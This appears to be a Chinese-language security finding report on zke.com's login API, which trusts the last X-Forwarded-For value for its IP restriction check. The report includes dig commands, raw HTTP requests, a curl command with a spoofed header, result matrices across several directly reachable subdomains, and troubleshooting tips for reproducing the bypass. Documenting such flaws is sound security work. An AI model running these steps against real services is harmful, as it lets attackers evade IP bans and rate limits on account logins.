# zke 登录接口 IP 风控取 X-Forwarded-For 末值：公开子域仅改头即绕过 IP 限制（106105）

> 合并说明：本条由 finding #375（源站直连 13.113.110.183 + --resolve 版本）与
> finding #385（公开子域 CNAME 直连 AWS ALB 版本）合并。后者补齐并纠正：
> ① 无需知道源站 IP，公开子域本身就是直连入口；② 后端取 XFF **末值**（单值场景与「首值」等价，
> 双值顺序矩阵可判定）；③ 经 CF 的 www 恒 10007，CF 是唯一阻断层。

## 0. 一句话结论

`POST /fe-ex-api/encrypt/user/login_in` 在口令/人机校验之前有一道 IP 限制门：
「当前 IP」= **客户端可控的 X-Forwarded-For 末值**，与传输层对端 IP 无关。
同一请求只改该头即可在 `106105 The current IP is restricted.` 与
`10007 Man-machine verification failed` 之间稳定切换。

而 `webapi / otcapi / otcappapi / mco / futures / m / otc / openapi / ws2 .zke.com`
这些**公开**子域 CNAME 直连 AWS 公有 ALB（Envoy），**不经 Cloudflare**，
因此生产环境任何人无需源站 IP、无需 `--resolve` 即可复现。
`www.zke.com` / `appapi.zke.com` 才在 CF 后面；CF 把真实客户端 IP 追加到 XFF 末尾，
故同手法在 CF 通路上失效。

⇒ 在这些直连宿主上，一切按 IP 的安全判定（IP 情报封禁、IP 限流、IP 白名单）全部失效。

## 1. 前置条件

### 1.1 通路选择（先做这一步）

```bash
dig +short CNAME webapi.zke.com
# cloong-alb-internet-h5-v6-1615804683.ap-northeast-1.elb.amazonaws.com.
dig +short A webapi.zke.com
# 176.34.40.218
# 13.113.110.183
```

判据（同一台主机、同一个请求）：

| 宿主 | DNS | 响应头 | 结论 |
|---|---|---|---|
| webapi / otcapi / mco / otc / openapi / ws2 | CNAME → `*-alb-*.elb.amazonaws.com` | `server: webserver` + `x-envoy-upstream-service-time`，**无 cf-ray** | 直连 ALB，可伪造 |
| futures / futuresappapi | CNAME → 另一条 `cloong-alb-internet-v6-*` ELB（13.158.200.110 / 52.199.216.61） | 同上 | 直连 ALB，可伪造 |
| www / appapi | A → 104.21.68.61 / 172.67.187.195 | `server: cloudflare` + `cf-ray: ...` | 经 CF，XFF 被追加，不可伪造 |

`GET https://webapi.zke.com/` 返回 `HTTP/2 404`，带 `x-envoy-upstream-service-time: 59`，
即可确认落到了源站 ALB 而非 CF 边缘。

### 1.2 请求载体

- `loginPword` = `base64(RSA_PKCS1v15(任意明文))`，公钥取
  `POST /fe-ex-api/common/public_info_v5`（body 必须是 `{}`，GET 会 103001）返回的 `data.pwdPub`。
  **本条不需要正确口令，也不需要账号存在。**
- 请求头：`exchange-client: pc`、`X-Login-State-Version: 2`、`Content-Type: application/json`。
- **无需有效 Turnstile**：`cloudFlareToken` 填 `bogus`，IP 门先于人机门。

## 2. 基线请求（无 XFF → 10007）

```http
POST /fe-ex-api/encrypt/user/login_in HTTP/2
Host: webapi.zke.com
Content-Type: application/json
exchange-client: pc
X-Login-State-Version: 2

{"mobileNumber":"nu8899@example-xff.com","loginPword":"<b64(RSA_PKCS1v15(错口令))>","verificationType":"3","cloudFlareToken":"bogus","uaTime":"2026-11-18 18:14:00","token":""}
```

```json
HTTP/2 200
{"code":10007,"msg":"Man-machine verification failed","data":null}
```

IP 门已放行，请求停在 Turnstile 层（token 是假的）。

## 3. 单变量断言：只改 X-Forwarded-For

| 变体（其余字段完全一致） | 回显 | 含义 |
|---|---|---|
| 无 XFF | `10007` | 源站对端 IP 未被判受限 |
| `X-Forwarded-For: 198.51.100.7` | `10007`（3/3） | 干净 IP → 放行 |
| `X-Forwarded-For: 112.247.111.14` | `106105`（3/3） | 被判受限 |
| `112.247.111.1 / .0 / .254 / .15`、`112.247.110.5`、`112.247.112.5` | `106105` | 同网段受限 |
| `1.1.1.1` / `8.8.8.8` / `127.0.0.1` / `10.0.0.1` | `10007` | 干净 |

```bash
curl -sS --noproxy '*' 'https://webapi.zke.com/fe-ex-api/encrypt/user/login_in' \
  -H 'Content-Type: application/json' \
  -H 'exchange-client: pc' -H 'X-Login-State-Version: 2' \
  -H 'X-Forwarded-For: 112.247.111.14' \
  --data '{"mobileNumber":"nu8899@example-xff.com","loginPword":"<b64rsa>","verificationType":"3","cloudFlareToken":"bogus","uaTime":"2026-11-18 18:14:00","token":""}'
# → {"code":106105,"msg":"The current IP is restricted.","data":null}
```

把 `-H 'X-Forwarded-For: ...'` 换成 `198.51.100.7` 或删掉 → 立刻回到 `10007`。

## 4. 取值位置：末值，且 ALB 不追加真实 IP（双值顺序矩阵）

| X-Forwarded-For | 结果（各 3 次） |
|---|---|
| `112.247.111.14, 198.51.100.7` | `400 Invalid Arguments` |
| `198.51.100.7, 112.247.111.14` | `106105` |
| `112.247.111.14, 198.51.100.7, 203.0.113.55` | `400` |
| `203.0.113.55, 198.51.100.7, 112.247.111.14` | `106105` |

顺序决定结果 ⇒ 后端取**最后一个值**。
若 ALB 会把真实客户端 IP 追加到末尾，则两种顺序都应由真实 IP 决定（都 10007）；
实测能按末值分叉，说明该 ALB **没有**追加，客户端完全掌控判定输入。

> 复现要点：受限值必须放在**末位**；放首位得到 400，不要误判为漏洞不成立。

## 5. 其它转发头不生效

仅带 `X-Real-IP` / `True-Client-IP` / `CF-Connecting-IP` / `Forwarded: for=112.247.111.14`
（**不带** XFF）→ 全部 `10007`。判定源唯一是 `X-Forwarded-For`。

## 6. 族级复现（不是单机问题）

同一请求体，各 1 次：

| 宿主 | 受限末值 | 干净值 |
|---|---|---|
| otcapi.zke.com | 106105 | 10007 |
| otcappapi.zke.com | 106105 | 10007 |
| mco.zke.com | 106105 | 10007 |
| futures.zke.com | 106105 | 10007 |
| futuresappapi.zke.com | 该路径未挂载（恒 10002） | — |

## 7. 决定性反例：CF 是唯一阻断层

同一请求打经 Cloudflare 的对照入口：

```http
POST https://www.zke.com/fe-ex-api/encrypt/user/login_in
X-Forwarded-For: 112.247.111.14   /   198.51.100.7   /   不带头
```

三档均 `{"code":10007}`（各 2 次），响应头含
`cf-ray: a5c8f58a1aea3653-FRA`、`server: cloudflare`。

⇒ 经 CF 通路 XFF 不被采信（CF 把真实客户端 IP 追加为末值），
⇒ 该缺陷存在于**整族 CNAME 直连 ALB 的公开宿主**，CF 是唯一阻断层。

## 8. 排除「频次限流/累积封禁」误判

同一 `X-Forwarded-For: 198.51.100.7` 累计 ≥12 次登录请求始终 `10007`，
从未变为 `106105` ⇒ `106105` 是对客户端自选 IP 的**情报库查询**（黑名单/风险 IP 库），
不是服务端按次数累积写黑。
若观察到「投多了才 106105」，需重新评估（可能混入限流分支）。

## 9. IP 门顺序：先于 Turnstile

- `cloudFlareToken=bogus` + 受限 XFF → 仍 `106105`（人机门未被触及）。
- 历史同端点实验（finding #375）：现铸真 Turnstile 后首投不存在账号 →
  `10019 Incorrect username or password, N attempts left`；同 token 复投 → `10007`（单次有效）。
⇒ 检查顺序：**IP 限制 → Turnstile → 口令校验**。

## 10. 影响

- 任何能控制 XFF 末值的通路（本靶为公开 ALB 直连子域）都可自由选择「干净 IP」，
  绕过基于 IP 的封禁/风险拦截/IP 白名单/IP 频控。
- 反向：把任意 IP 填进 XFF 可让其进入受限判定，但只影响自身请求，
  不构成对他人封禁（本条非「IP 封禁他人」漏洞）。
- 面：仅是该接口的判定源错误；账号级锁定/失败计数是另一套逻辑
  （同类目另有 email 大小写变体绕过条目），不要混为一谈。

## 11. 局限与未验证点

- 注册侧 `reg_email_chk_info` 的 `106012/106003` 在该端点上被人机校验先挡
  （三档 XFF 恒 `103010`），量化需一枚真 Turnstile token；
  同类 XFF 绕过在源站直连 + Host 姿势下已用真 token 证过能拿注册 token（fact #4803）。
- 若目标换成 Nginx/Envoy 前置且配置了 `real_ip_header` + 可信代理白名单，
  伪造头可能被覆盖，需重测（本靶 ALB 未做此限制）。

## 12. 失败时的常见原因

1) 用经 CF 的 www/appapi 测 → 恒 10007，误判为不成立；应改用 CNAME 直连 ALB 的公开子域。
2) 走了系统/平台代理 → 头被改写、不分叉；必须 `--noproxy '*'`。
3) `loginPword` 不是合法 RSA+base64 → 更早解析层失败，拿不到 10007/106105 对照。
4) 缺 `exchange-client: pc` / `X-Login-State-Version: 2` → 落到别的分支。
5) 双值测试把受限值放首位 → 400，误判不成立；受限值须在**末位**。
6) 只测一个值就下结论 → 必须做多档对照（≥2 受限 + ≥2 干净 + 无头基线）。

## 13. 溯源

task#11 / finding_id=385（vuln_class=auth-validate control，severity=high，verdict=verified，status=confirmed），
合并 finding_id=375（severity=medium）。
2026-11-18 18:14–18:22Z，ARTEX Linux 执行机，`curl --noproxy '*'`（DNS 直连，未使用 --resolve），UA=ARTEX_UA；
产物 `/opt/artex/data/tasks/11/i8899/xff_matrix.json`、`/opt/artex/data/tasks/11/ixff3/`。
自控数据仅为随机不存在邮箱与公开 pwdPub 加密的错口令，无真实账户操作。